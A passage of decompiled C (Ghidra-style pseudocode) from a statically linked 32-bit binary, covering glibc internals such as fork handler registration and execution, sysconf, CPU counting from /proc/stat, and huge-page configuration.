      ppuVar12 = (undefined4 **)*ppuVar12;
    } while (ppuVar12 != &_dl_stack_used);
    ppuVar12 = (undefined4 **)_dl_stack_user;
    if ((undefined4 **)_dl_stack_user != &_dl_stack_user) {
LAB_080629c0:
      do {
        if (ppuVar2 != ppuVar12 + -0x18) {
          __getrandom_reset_state(ppuVar12 + -0x18);
        }
        ppuVar12 = (undefined4 **)*ppuVar12;
      } while (ppuVar12 != &_dl_stack_user);
    }
    if ((undefined4 **)_dl_stack_used != &_dl_stack_used) {
      _dl_stack_used[1] = &_dl_stack_cache;
      *DAT_080f8d54 = _dl_stack_cache;
      _dl_stack_cache[1] = DAT_080f8d54;
      _dl_stack_cache = _dl_stack_used;
    }
  }
  puVar10 = ppuVar2[0x18];
  piVar3 = ppuVar2[0x19];
  puVar10[1] = piVar3;
  *piVar3 = (int)puVar10;
  DAT_080f8d4c = &_dl_stack_user;
  DAT_080f8d54 = &_dl_stack_used;
  _dl_stack_used = &_dl_stack_used;
  _dl_stack_user = &_dl_stack_user;
  if (*(char *)(in_GS_OFFSET + 0x20a) == '\0') {
    _dl_stack_used = ppuVar2 + 0x18;
    ppuVar2[0x18] = &_dl_stack_used;
    ppuVar2[0x19] = &_dl_stack_used;
    DAT_080f8d54 = _dl_stack_used;
  }
  else {
    _dl_stack_user = ppuVar2 + 0x18;
    ppuVar2[0x18] = &_dl_stack_user;
    ppuVar2[0x19] = &_dl_stack_user;
    DAT_080f8d4c = _dl_stack_user;
  }
  iVar4 = 0;
  __run_postfork_handlers(1,bVar13,uVar15);
LAB_08062bbe:
  if (iVar1 != *(int *)(in_GS_OFFSET + 0x14)) {
    __stack_chk_fail();
  }
  return iVar4;
}

// ---- __register_atfork @ 08062e00 ----
undefined4
__register_atfork(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  char cVar4;
  undefined4 *puVar5;
  int iVar6;
  int iVar7;
  bool bVar8;
  
  LOCK();
  bVar8 = atfork_lock == 0;
  if (bVar8) {
    atfork_lock = 1;
  }
  UNLOCK();
  if (!bVar8) {
    __lll_lock_wait_private(&atfork_lock);
  }
  if (fork_handler_counter == 0 && DAT_080f884c == 0) {
    fork_handlers = 0;
    DAT_080f8864 = 0x30;
    DAT_080f8868 = &DAT_080f886c;
LAB_08062e4d:
    puVar5 = DAT_080f8868 + fork_handlers * 6;
  }
  else {
    if (DAT_080f8864 == -1) goto LAB_08062f50;
    if (fork_handlers != DAT_080f8864) goto LAB_08062e4d;
    cVar4 = __libc_dynarray_emplace_enlarge(&fork_handlers,&DAT_080f886c,0x18);
    if (cVar4 == '\0') {
      if (DAT_080f8868 != &DAT_080f886c) {
        free(DAT_080f8868);
      }
      DAT_080f8868 = &DAT_080f886c;
      fork_handlers = 0;
      DAT_080f8864 = -1;
      goto LAB_08062f50;
    }
    puVar5 = DAT_080f8868 + fork_handlers * 6;
  }
  uVar3 = DAT_080f884c;
  uVar1 = fork_handler_counter;
  fork_handlers = fork_handlers + 1;
  if (puVar5 != (undefined4 *)0x0) {
    *puVar5 = param_1;
    iVar6 = uVar1 + 1;
    puVar5[1] = param_2;
    puVar5[2] = param_3;
    puVar5[3] = param_4;
    uVar1 = (uint)(0xfffffffe < uVar1);
    iVar7 = uVar3 + uVar1;
    if (CARRY4(uVar3,uVar1)) {
      __libc_fatal("fork handler counter overflow");
    }
    puVar5[4] = iVar6;
    puVar5[5] = iVar7;
    iVar2 = atfork_lock;
    LOCK();
    atfork_lock = 0;
    UNLOCK();
    fork_handler_counter = iVar6;
    DAT_080f884c = iVar7;
    if (1 < iVar2) {
      __lll_lock_wake_private(&atfork_lock);
    }
    return 0;
  }
LAB_08062f50:
  iVar6 = atfork_lock;
  LOCK();
  atfork_lock = 0;
  UNLOCK();
  if (1 < iVar6) {
    __lll_lock_wake_private(&atfork_lock);
  }
  return 0xc;
}

// ---- __unregister_atfork @ 08062fe0 ----
void __unregister_atfork(int param_1)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  uint uVar4;
  int iVar5;
  int iVar6;
  bool bVar7;
  
  LOCK();
  bVar7 = atfork_lock == 0;
  if (bVar7) {
    atfork_lock = 1;
  }
  UNLOCK();
  if (!bVar7) {
    __lll_lock_wait_private(&atfork_lock);
  }
  iVar5 = fork_handlers;
  if (fork_handlers != 0) {
    iVar6 = 0;
    puVar3 = DAT_080f8868;
    do {
      if (param_1 == puVar3[3]) {
        puVar1 = DAT_080f8868 + fork_handlers * 6;
        puVar2 = puVar3;
        while (puVar3 = puVar3 + 6, puVar3 != puVar1) {
          if (puVar3[3] != param_1) {
            *puVar2 = *puVar3;
            puVar2[1] = puVar3[1];
            puVar2[2] = puVar3[2];
            puVar2[3] = puVar3[3];
            puVar2[4] = puVar3[4];
            puVar2[5] = puVar3[5];
            puVar2 = puVar2 + 6;
          }
        }
        if (puVar1 != puVar2) {
          bVar7 = false;
          uVar4 = 0;
          do {
            if (iVar5 != 0) {
              iVar5 = iVar5 + -1;
              bVar7 = true;
            }
            uVar4 = uVar4 + 1;
          } while (uVar4 < (uint)(((int)puVar1 - (int)puVar2 >> 3) * -0x55555555));
          if (bVar7) {
            fork_handlers = iVar5;
          }
        }
        break;
      }
      iVar6 = iVar6 + 1;
      puVar3 = puVar3 + 6;
    } while (fork_handlers != iVar6);
  }
  iVar5 = atfork_lock;
  LOCK();
  atfork_lock = 0;
  UNLOCK();
  if (1 < iVar5) {
    __lll_lock_wake_private(&atfork_lock);
  }
  return;
}

// ---- __run_prefork_handlers @ 08063150 ----
undefined8 __run_prefork_handlers(char param_1)

{
  uint *puVar1;
  code *pcVar2;
  uint uVar3;
  int iVar4;
  uint *puVar5;
  uint uVar6;
  uint extraout_ECX;
  undefined4 *extraout_EDX;
  undefined4 *puVar7;
  uint uVar8;
  undefined1 *puVar9;
  undefined1 *puVar10;
  uint uVar11;
  bool bVar12;
  undefined4 auStack_60 [4];
  char cStack_4d;
  uint auStack_4c [4];
  undefined1 local_3c [4];
  uint local_38 [2];
  char local_2d;
  
  puVar10 = local_3c;
  local_2d = param_1;
  puVar9 = local_3c;
  if (param_1 != '\0') goto LAB_08063220;
LAB_08063172:
  *(undefined4 *)(puVar9 + 0x10) = fork_handler_counter;
  *(undefined4 *)(puVar9 + 0x14) = DAT_080f884c;
  if (fork_handlers == 0) {
LAB_080632b0:
    return *(undefined8 *)(puVar9 + 0x10);
  }
  uVar11 = fork_handlers - 1;
  uVar6 = fork_handlers;
  uVar8 = fork_handlers;
  if (fork_handlers <= uVar11) goto LAB_0806325d;
LAB_080631a1:
  puVar7 = (undefined4 *)(DAT_080f8868 + uVar11 * 0x18);
  *(undefined4 *)(puVar9 + 8) = puVar7[4];
  *(undefined4 *)(puVar9 + 4) = puVar7[5];
  pcVar2 = (code *)*puVar7;
  if (pcVar2 != (code *)0x0) {
    if (puVar9[0xf] != '\0') goto LAB_08063270;
    *(uint *)(puVar9 + 0x18) = uVar6;
    *(undefined4 *)(puVar9 + -4) = 0x80631d2;
    (*pcVar2)();
    uVar6 = *(uint *)(puVar9 + 0x18);
    uVar8 = fork_handlers;
  }
LAB_080631e2:
  puVar5 = (uint *)(DAT_080f8868 + -0x20 + uVar6 * 0x18);
  while( true ) {
    uVar6 = uVar11;
    if (uVar6 == 0) goto LAB_080632b0;
    uVar11 = uVar6 - 1;
    if (uVar8 <= uVar11) break;
    puVar1 = puVar5 + 1;
    uVar3 = *puVar5;
    puVar5 = puVar5 + -6;
    if (*puVar1 < *(uint *)(puVar9 + 4) ||
        *puVar1 - *(uint *)(puVar9 + 4) < (uint)(uVar3 < *(uint *)(puVar9 + 8))) goto LAB_08063250;
  }
  *(uint *)(puVar9 + -0xc) = uVar11;
  puVar10 = puVar9 + -0x10;
  *(uint *)(puVar9 + -0x10) = uVar8;
  *(undefined4 *)(puVar9 + -0x14) = 0x806321c;
  __libc_dynarray_at_failure();
LAB_08063220:
  LOCK();
  bVar12 = atfork_lock == 0;
  if (bVar12) {
    atfork_lock = 1;
  }
  UNLOCK();
  puVar9 = puVar10;
  if (!bVar12) {
    *(int **)(puVar10 + -0x10) = &atfork_lock;
    *(undefined4 *)(puVar10 + -0x14) = 0x8063246;
    __lll_lock_wait_private();
  }
  goto LAB_08063172;
LAB_08063250:
  uVar11 = uVar6 - 1;
  if (uVar8 <= uVar11) {
LAB_0806325d:
    *(uint *)(puVar9 + -0xc) = uVar11;
    *(uint *)(puVar9 + -0x10) = uVar8;
    *(undefined4 *)(puVar9 + -0x14) = 0x8063269;
    __libc_dynarray_at_failure();
    uVar6 = extraout_ECX;
    puVar7 = extraout_EDX;
    puVar9 = puVar9 + -0x10;
LAB_08063270:
    iVar4 = atfork_lock;
    LOCK();
    atfork_lock = 0;
    UNLOCK();
    if (iVar4 < 2) {
      *(uint *)(puVar9 + 0x18) = uVar6;
      pcVar2 = (code *)*puVar7;
      *(undefined4 *)(puVar9 + -4) = 0x8063283;
      (*pcVar2)();
      uVar6 = *(uint *)(puVar9 + 0x18);
    }
    else {
      *(uint *)(puVar9 + 0x1c) = uVar6;
      *(undefined4 **)(puVar9 + 0x18) = puVar7;
      *(int **)(puVar9 + -0x10) = &atfork_lock;
      *(undefined4 *)(puVar9 + -0x14) = 0x80632d9;
      __lll_lock_wake_private();
      pcVar2 = (code *)**(undefined4 **)(puVar9 + 0x18);
      *(undefined4 *)(puVar9 + -0x14) = 0x80632df;
      (*pcVar2)();
      uVar6 = *(uint *)(puVar9 + 0x1c);
    }
    LOCK();
    bVar12 = atfork_lock == 0;
    if (bVar12) {
      atfork_lock = 1;
    }
    UNLOCK();
    uVar8 = fork_handlers;
    if (!bVar12) {
      *(uint *)(puVar9 + 0x18) = uVar6;
      *(int **)(puVar9 + -0x10) = &atfork_lock;
      *(undefined4 *)(puVar9 + -0x14) = 0x80632fd;
      __lll_lock_wait_private();
      uVar6 = *(uint *)(puVar9 + 0x18);
      uVar8 = fork_handlers;
    }
    goto LAB_080631e2;
  }
  goto LAB_080631a1;
}

// ---- __run_postfork_handlers @ 08063320 ----
void __run_postfork_handlers
               (undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  code *pcVar2;
  int iVar3;
  uint uVar4;
  uint *puVar5;
  uint uVar6;
  int iVar7;
  int extraout_EDX;
  undefined1 *puVar8;
  undefined1 *puVar9;
  uint uVar10;
  bool bVar11;
  int aiStack_60 [6];
  char acStack_45 [5];
  undefined4 uStack_40;
  undefined1 auStack_3c [4];
  int local_38 [4];
  undefined1 local_25;
  undefined4 local_24;
  uint auStack_20 [4];
  
  auStack_20[3] = 0x8063329;
  puVar9 = auStack_3c;
  local_38[2] = param_3;
  local_38[3] = param_4;
  local_25 = (char)param_2;
  local_38[0] = 0x386c;
  if (fork_handlers != 0) {
    local_24 = param_2;
    uVar10 = 0;
    uVar6 = fork_handlers;
    puVar9 = auStack_3c;
LAB_0806336a:
    uVar4 = uVar10 * 0x18;
    iVar7 = *(int *)((int)&PTR_080f4ffc + *(int *)(puVar9 + 4)) + uVar4;
    uVar1 = *(uint *)(iVar7 + 0x10);
    *(undefined4 *)(puVar9 + 8) = *(undefined4 *)(iVar7 + 0x14);
    if (*(uint *)(puVar9 + 8) <= *(uint *)(puVar9 + 0x10) &&
        (uint)(*(uint *)(puVar9 + 0xc) < uVar1) <= *(uint *)(puVar9 + 0x10) - *(uint *)(puVar9 + 8))
    {
      if (puVar9[0x17] != '\0') goto LAB_080633d8;
      if (*(int *)(puVar9 + 0x40) == 1) {
        pcVar2 = *(code **)(iVar7 + 8);
        if (pcVar2 != (code *)0x0) {
          *(undefined4 *)(puVar9 + -4) = 0x80634cd;
          (*pcVar2)();
          goto LAB_0806346d;
        }
      }
      else if ((*(int *)(puVar9 + 0x40) == 2) &&
              (pcVar2 = *(code **)(iVar7 + 4), pcVar2 != (code *)0x0)) {
        *(undefined4 *)(puVar9 + -4) = 0x806346d;
        (*pcVar2)();
LAB_0806346d:
        uVar6 = *(uint *)((int)&_GLOBAL_OFFSET_TABLE_ + *(int *)(puVar9 + 4));
        if (uVar6 <= uVar10) goto LAB_0806341f;
        goto LAB_08063478;
      }
LAB_080633b5:
      uVar10 = uVar10 + 1;
      puVar8 = puVar9;
      do {
        puVar9 = puVar8;
        if (uVar6 <= uVar10) break;
        uVar6 = *(uint *)((int)&_GLOBAL_OFFSET_TABLE_ + *(int *)(puVar8 + 4));
        if (uVar10 < uVar6) goto LAB_0806336a;
        *(uint *)(puVar8 + -0xc) = uVar10;
        puVar9 = puVar8 + -0x10;
        *(uint *)(puVar8 + -0x10) = uVar6;
        *(undefined4 *)(puVar8 + -0x14) = 0x80633d5;
        __libc_dynarray_at_failure();
        iVar7 = extraout_EDX;
LAB_080633d8:
        iVar3 = atfork_lock;
        LOCK();
        atfork_lock = 0;
        UNLOCK();
        if (iVar3 < 2) {
          if (*(int *)(puVar9 + 0x40) == 1) goto LAB_08063500;
LAB_080633f4:
          if ((*(int *)(puVar9 + 0x40) == 2) &&
             (pcVar2 = *(code **)(iVar7 + 4), pcVar2 != (code *)0x0)) {
            *(undefined4 *)(puVar9 + -4) = 0x8063525;
            (*pcVar2)();
          }
        }
        else {
          *(int *)(puVar9 + 0x1c) = iVar7;
          *(int **)(puVar9 + -0x10) = &atfork_lock;
          *(undefined4 *)(puVar9 + -0x14) = 0x80634e3;
          __lll_lock_wake_private();
          iVar7 = *(int *)(puVar9 + 0x1c);
          if (*(int *)(puVar9 + 0x40) != 1) goto LAB_080633f4;
LAB_08063500:
          pcVar2 = *(code **)(iVar7 + 8);
          if (pcVar2 != (code *)0x0) {
            *(undefined4 *)(puVar9 + -4) = 0x806350d;
            (*pcVar2)();
          }
        }
        LOCK();
        bVar11 = atfork_lock == 0;
        if (bVar11) {
          atfork_lock = 1;
        }
        UNLOCK();
        if (!bVar11) {
          *(int **)(puVar9 + -0x10) = &atfork_lock;
          *(undefined4 *)(puVar9 + -0x14) = 0x806356f;
          __lll_lock_wait_private();
        }
        uVar6 = *(uint *)((int)&_GLOBAL_OFFSET_TABLE_ + *(int *)(puVar9 + 4));
        if (uVar10 < uVar6) {
LAB_08063478:
          iVar7 = *(int *)((int)&PTR_080f4ffc + *(int *)(puVar9 + 4));
          *(uint *)(puVar9 + 0x1c) = *(uint *)(iVar7 + 0x10 + uVar4) ^ uVar1;
          uVar4 = *(uint *)(puVar9 + 8) ^ *(uint *)(iVar7 + 0x14 + uVar4);
          puVar5 = (uint *)(puVar9 + 0x1c);
          *puVar5 = *puVar5 | uVar4;
          if (*puVar5 == 0) goto LAB_080633b5;
        }
        else {
LAB_0806341f:
          if (uVar6 == 0) break;
          iVar7 = *(int *)((int)&PTR_080f4ffc + *(int *)(puVar9 + 4));
        }
        uVar4 = *(uint *)(puVar9 + 8);
        puVar5 = (uint *)(iVar7 + 0x10);
        uVar10 = 0;
        while (puVar8 = puVar9, puVar5[1] <= uVar4 && (uint)(uVar1 < *puVar5) <= uVar4 - puVar5[1])
        {
          uVar10 = uVar10 + 1;
          puVar5 = puVar5 + 6;
          if (uVar6 <= uVar10) goto LAB_080634a0;
        }
      } while( true );
    }
LAB_080634a0:
    param_2 = *(undefined4 *)(puVar9 + 0x18);
  }
  iVar7 = atfork_lock;
  if ((char)param_2 != '\0') {
    LOCK();
    atfork_lock = 0;
    UNLOCK();
    if (1 < iVar7) {
      *(int **)(puVar9 + -0x10) = &atfork_lock;
      *(undefined4 *)(puVar9 + -0x14) = 0x8063550;
      __lll_lock_wake_private();
    }
  }
  return;
}

// ---- __libc_atfork_freemem @ 08063580 ----
void __libc_atfork_freemem(void)

{
  int iVar1;
  bool bVar2;
  
  LOCK();
  bVar2 = atfork_lock == 0;
  if (bVar2) {
    atfork_lock = 1;
  }
  UNLOCK();
  if (!bVar2) {
    __lll_lock_wait_private(&atfork_lock);
  }
  if (DAT_080f8868 != &DAT_080f886c) {
    free(DAT_080f8868);
  }
  iVar1 = atfork_lock;
  DAT_080f8868 = &DAT_080f886c;
  fork_handlers = 0;
  DAT_080f8864 = 0x30;
  LOCK();
  atfork_lock = 0;
  UNLOCK();
  if (1 < iVar1) {
    __lll_lock_wake_private(&atfork_lock);
    return;
  }
  return;
}

// ---- sysconf @ 08063800 ----
long sysconf(int __name)

{
  int iVar1;
  long lVar2;
  int iVar3;
  char *pcVar4;
  uint uVar5;
  int in_GS_OFFSET;
  rlimit local_48;
  char local_40 [32];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x8063809;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  if (__name - 0xb9U < 0xf) {
    if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
      lVar2 = __cache_sysconf();
      return lVar2;
    }
    goto LAB_08063d8f;
  }
  pcVar4 = _dl_minsigstacksize;
  if (0x8b < __name) {
    if (__name == 0xf9) {
      if (_dl_minsigstacksize == (char *)0x0) {
        if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
          __libc_assert_fail("GLRO(dl_minsigstacksize) != 0",
                             "../sysdeps/unix/sysv/linux/x86/../sysconf.c",0x57,"linux_sysconf");
        }
        goto LAB_08063d8f;
      }
    }
    else if (__name == 0xfa) {
      if (_dl_minsigstacksize == (char *)0x0) {
        if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
          __libc_assert_fail("minsigstacksize != 0","../sysdeps/unix/sysv/linux/sysconf-sigstksz.h",
                             0x19,"sysconf_sigstksz");
        }
        goto LAB_08063d8f;
      }
      pcVar4 = (char *)((int)_dl_minsigstacksize * 4);
      if ((int)_dl_minsigstacksize < 0x800) {
        pcVar4 = (char *)0x2000;
      }
    }
    else if (__name == 0x95) {
_L14:
      pcVar4 = (char *)0x31069;
    }
    else {
      if (0xa4 < __name) {
        switch(__name) {
        case 0xa5:
        case 0xa6:
        case 0xa7:
        case 0xa8:
        case 0xa9:
        case 0xaa:
        case 0xab:
        case 0xac:
        case 0xad:
        case 0xae:
        case 0xaf:
        case 0xb5:
        case 0xb6:
        case 0xb7:
        case 0xb8:
        case 0xf2:
        case 0xf3:
        case 0xf4:
        case 0xf5:
        case 0xf6:
          goto _L28;
        case 0xb0:
        case 0xb1:
        case 0xed:
        case 0xee:
          goto _L47;
        case 0xb2:
        case 0xef:
_L46:
          iVar1 = *(int *)(in_GS_OFFSET + 0x14);
          break;
        case 0xb3:
        case 0xf0:
_L45:
          iVar1 = *(int *)(in_GS_OFFSET + 0x14);
          break;
        case 0xb4:
          pcVar4 = (char *)0x40;
          goto LAB_08063880;
        default:
          goto _L43;
        case 0xeb:
        case 0xec:
          goto _L14;
        }
        if (local_20 == iVar1) {
          lVar2 = __sysconf_check_spec();
          return lVar2;
        }
        goto LAB_08063d8f;
      }
LAB_08063b10:
      uVar5 = 1 << ((char)__name + 0x7aU & 0x1f);
      if ((uVar5 & 0x3d47fff7) != 0) goto _L28;
      if ((uVar5 & 0x42180008) != 0) goto _L14;
      if ((uVar5 & 0xa00000) == 0) goto _L43;
_L47:
      pcVar4 = (char *)0x1;
    }
    goto LAB_08063880;
  }
  if (0x89 < __name) goto _L14;
  if (__name != 3) {
    if (__name == 0x22) {
      iVar1 = getrlimit(__RLIMIT_SIGPENDING,&local_48);
      pcVar4 = (char *)local_48.rlim_cur;
      if (iVar1 != 0) {
        iVar1 = __open_nocancel("/proc/sys/kernel/rtsig-max",0x80000);
        if (iVar1 == -1) goto _L28;
        goto LAB_0806395c;
      }
    }
    else if (__name == 0) {
      iVar1 = getrlimit(RLIMIT_STACK,&local_48);
      pcVar4 = (char *)0x20000;
      if (((iVar1 == 0) && ((char *)0x7ffff < local_48.rlim_cur)) &&
         (pcVar4 = (char *)(local_48.rlim_cur >> 2), (char *)0x600000 < pcVar4)) {
        pcVar4 = (char *)0x600000;
      }
    }
    else {
      if (0x85 < __name) goto LAB_08063b10;
      if (__name < 0x47) {
        if (__name < 0x2e) {
          if (-1 < __name) goto LAB_08063acc;
        }
        else {
          uVar5 = 1 << ((char)__name - 0x2eU & 0x1f);
          if ((uVar5 & 0x1fbf98) != 0) goto _L28;
          if ((uVar5 & 0x600067) != 0) goto _L14;
          pcVar4 = (char *)0x400;
          if ((uVar5 & 0x1804000) != 0) goto LAB_08063880;
        }
        goto _L43;
      }
      switch(__name) {
      case 0x48:
      case 0x6a:
      case 0x6b:
        goto _L61;
      case 0x49:
      case 0x5a:
        pcVar4 = (char *)0x4;
        break;
      case 0x4a:
        pcVar4 = (char *)0x400;
        break;
      case 0x4b:
        if (_dl_minsigstacksize == (char *)0x0) {
          if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
            __libc_assert_fail("pthread_stack_min != 0",
                               "../sysdeps/unix/sysv/linux/sysconf-pthread_stack_min.h",0x1a,
                               "__get_pthread_stack_min");
          }
          goto LAB_08063d8f;
        }
        if ((int)_dl_minsigstacksize < 0x4000) {
          pcVar4 = (char *)0x4000;
        }
        break;
      case 0x4c:
      case 0x5c:
      case 0x61:
      case 0x74:
      case 0x75:
        goto _L28;
      case 0x4d:
      case 0x4e:
      case 0x4f:
      case 0x50:
      case 0x51:
      case 0x52:
      case 0x5f:
      case 0x60:
      case 0x84:
      case 0x85:
        goto _L14;
      case 0x53:
        pcVar4 = (char *)get_nprocs_conf();
        break;
      case 0x54:
        pcVar4 = (char *)get_nprocs();
        break;
      case 0x55:
        pcVar4 = (char *)get_phys_pages();
        break;
      case 0x56:
        pcVar4 = (char *)get_avphys_pages();
        break;
      case 0x57:
      case 0x68:
      case 0x79:
      case 0x7a:
      case 0x7b:
      case 0x7c:
        goto _L50;
      case 0x58:
        pcVar4 = (char *)0x2000;
        break;
      case 0x59:
        pcVar4 = (char *)0x2bc;
        break;
      case 0x5b:
      case 0x5d:
      case 0x5e:
      case 0x62:
      case 99:
      case 100:
      case 0x7d:
      case 0x7e:
      case 0x81:
      case 0x82:
      case 0x83:
        goto _L47;
      case 0x65:
        pcVar4 = (char *)0x8;
        break;
      case 0x66:
      case 0x6f:
        pcVar4 = (char *)0x7f;
        break;
      case 0x67:
      case 0x70:
        pcVar4 = (char *)0xffffff80;
        break;
      case 0x69:
        pcVar4 = (char *)0x80000000;
        break;
      case 0x6c:
        goto _L60;
      case 0x6d:
        goto _L59;
      case 0x6e:
      case 0x71:
        goto _L56;
      case 0x72:
        pcVar4 = (char *)0xffff8000;
        break;
      case 0x73:
        goto _L54;
      case 0x76:
        pcVar4 = (char *)0xffff;
        break;
      case 0x77:
        pcVar4 = (char *)0x1000;
        break;
      case 0x78:
        goto _L51;
      case 0x7f:
        goto _L46;
      case 0x80:
        goto _L45;
      default:
        pcVar4 = (char *)0x100;
      }
    }
    goto LAB_08063880;
  }
  iVar1 = __open_nocancel("/proc/sys/kernel/ngroups_max",0x80000);
  if (iVar1 == -1) {
_L33:
    pcVar4 = (char *)0x10000;
    goto LAB_08063880;
  }
LAB_0806395c:
  do {
    iVar3 = __read_nocancel(iVar1,local_40,0x1f);
    if (iVar3 != -1) {
      __close_nocancel(iVar1);
      if (iVar3 < 1) goto LAB_08063acc;
      local_40[iVar3] = '\0';
      pcVar4 = (char *)__isoc23_strtol(local_40,&local_48,10);
      if (((char *)local_48.rlim_cur == local_40) ||
         ((*(char *)local_48.rlim_cur != '\0' && (*(char *)local_48.rlim_cur != '\n'))))
      goto LAB_08063acc;
      goto LAB_08063880;
    }
  } while (*(int *)(in_GS_OFFSET + -8) == 4);
  __close_nocancel(iVar1);
LAB_08063acc:
  switch(__name) {
  case 0:
  case 6:
  case 0x17:
  case 0x18:
  case 0x1b:
  case 0x20:
  case 0x22:
  case 0x23:
    goto _L28;
  case 1:
    if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
      lVar2 = __get_child_max();
      return lVar2;
    }
    goto LAB_08063d8f;
  case 2:
    if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
      lVar2 = __getclktck();
      return lVar2;
    }
    goto LAB_08063d8f;
  case 3:
    goto _L33;
  case 4:
    if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
      iVar1 = getdtablesize();
      return iVar1;
    }
    goto LAB_08063d8f;
  case 5:
_L60:
    pcVar4 = (char *)0x10;
    break;
  case 7:
  case 8:
    goto _L47;
  case 9:
  case 10:
  case 0xb:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0xf:
  case 0x10:
  case 0x11:
  case 0x12:
  case 0x13:
  case 0x14:
  case 0x15:
  case 0x16:
  case 0x1d:
    goto _L14;
  case 0x19:
_L59:
    pcVar4 = (char *)0x14;
    break;
  case 0x1a:
  case 0x21:
_L50:
    pcVar4 = (char *)0x7fffffff;
    break;
  case 0x1c:
    pcVar4 = (char *)0x8000;
    break;
  case 0x1e:
    pcVar4 = (char *)getpagesize();
    break;
  case 0x1f:
  case 0x2a:
_L61:
    pcVar4 = (char *)0x20;
    break;
  case 0x24:
  case 0x26:
    pcVar4 = (char *)0x63;
    break;
  case 0x25:
  case 0x2b:
  case 0x2d:
_L51:
    pcVar4 = (char *)0x800;
    break;
  case 0x27:
    pcVar4 = (char *)0x3e8;
    break;
  case 0x28:
_L54:
    pcVar4 = (char *)0xff;
    break;
  default:
_L43:
    *(undefined4 *)(in_GS_OFFSET + -8) = 0x16;
    goto _L28;
  case 0x2c:
_L56:
    pcVar4 = (char *)0x7fff;
  }
LAB_08063880:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return (long)pcVar4;
  }
LAB_08063d8f:
  __stack_chk_fail();
_L28:
  pcVar4 = (char *)0xffffffff;
  goto LAB_08063880;
}

// ---- get_nproc_stat @ 08064f10 ----
int get_nproc_stat(void)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  int in_GS_OFFSET;
  int *local_424 [257];
  int local_20 [3];
  undefined4 uStack_14;
  
  iVar3 = 0;
  uStack_14 = 0x8064f1b;
  local_20[0] = *(int *)(in_GS_OFFSET + 0x14);
  local_424[0] = local_20;
  iVar1 = __open_nocancel("/proc/stat",0x80000);
  if (iVar1 != -1) {
    iVar3 = 0;
    while( true ) {
      pcVar2 = (char *)next_line(local_424,local_20);
      if ((((pcVar2 == (char *)0x0) || (*pcVar2 != 'c')) || (pcVar2[1] != 'p')) ||
         (pcVar2[2] != 'u')) break;
      iVar3 = iVar3 + (uint)((int)pcVar2[3] - 0x30U < 10);
    }
    __close_nocancel(iVar1);
  }
  if (local_20[0] == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar3;
  }
  __stack_chk_fail();
}

// ---- __malloc_hugepage_config @ 08065a70 ----
void __malloc_hugepage_config(uint param_1,uint *param_2,uint *param_3)

{
  char cVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  char *pcVar5;
  uint uVar6;
  char *pcVar7;
  int in_GS_OFFSET;
  bool bVar8;
  uint local_444;
  int local_440;
  char local_420 [1024];
  int local_20;
  
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  *param_2 = 0;
  *param_3 = 0;
  if (param_1 == 0) {
    iVar2 = __open64_nocancel("/proc/meminfo",0);
    local_444 = 0;
    local_440 = 0;
    if (iVar2 == -1) {
      *param_2 = 0;
    }
    else {
      while (iVar3 = __pread64_nocancel(iVar2,local_420,0x1ff,local_444,local_440), -1 < iVar3) {
        local_420[iVar3] = '\0';
        pcVar5 = strstr(local_420,"Hugepagesize:");
        if (pcVar5 != (char *)0x0) {
          cVar1 = pcVar5[0xe];
          if (((byte)(cVar1 - 0x30U) < 10) || (cVar1 == ' ')) {
            pcVar5 = pcVar5 + 0xf;
            iVar3 = 0;
            do {
              if (cVar1 != ' ') {
                iVar3 = cVar1 + -0x30 + iVar3 * 10;
              }
              while( true ) {
                cVar1 = *pcVar5;
                pcVar5 = pcVar5 + 1;
                if ((byte)(cVar1 - 0x30U) < 10) break;
                if (cVar1 != ' ') {
                  uVar6 = iVar3 << 10;
                  __close_nocancel(iVar2);
                  *param_2 = uVar6;
                  if (uVar6 != 0) {
                    iVar2 = 0;
                    for (; (uVar6 & 1) == 0; uVar6 = uVar6 >> 1 | 0x80000000) {
                      iVar2 = iVar2 + 1;
                    }
                    *param_3 = iVar2 << 0x1a | 0x40000;
                  }
                  goto LAB_08065bd5;
                }
              }
            } while( true );
          }
          break;
        }
        pcVar5 = rindex(local_420,10);
        if (pcVar5 == (char *)0x0) break;
        pcVar5 = pcVar5 + (1 - (int)local_420);
        bVar8 = CARRY4(local_444,(uint)pcVar5);
        local_444 = local_444 + (int)pcVar5;
        local_440 = local_440 + ((int)pcVar5 >> 0x1f) + (uint)bVar8;
      }
      __close_nocancel(iVar2);
      *param_2 = 0;
    }
  }
  else {
    iVar2 = __open64_nocancel("/sys/kernel/mm/hugepages",0x10000,0);
    if (iVar2 != -1) {
LAB_08065b10:
      iVar3 = getdents64(iVar2,local_420,0x400);
      if (1 < iVar3 + 1U) {
        pcVar5 = local_420;
LAB_08065b44:
        pcVar7 = pcVar5 + *(ushort *)(pcVar5 + 0x10);
        if (((pcVar5[0x13] == '.') || (iVar4 = strncmp(pcVar5 + 0x13,"hugepages-",10), iVar4 != 0))
           || (cVar1 = pcVar5[0x1d], 9 < (byte)(cVar1 - 0x30U))) goto LAB_08065b40;
        iVar4 = 0;
        pcVar5 = pcVar5 + 0x1e;
        do {
          iVar4 = cVar1 + -0x30 + iVar4 * 10;
          cVar1 = *pcVar5;
          pcVar5 = pcVar5 + 1;
        } while ((byte)(cVar1 - 0x30U) < 10);
        if (param_1 != iVar4 * 0x400) goto LAB_08065b40;
        *param_2 = param_1;
        iVar3 = 0;
        for (; (param_1 & 1) == 0; param_1 = param_1 >> 1 | 0x80000000) {
          iVar3 = iVar3 + 1;
        }
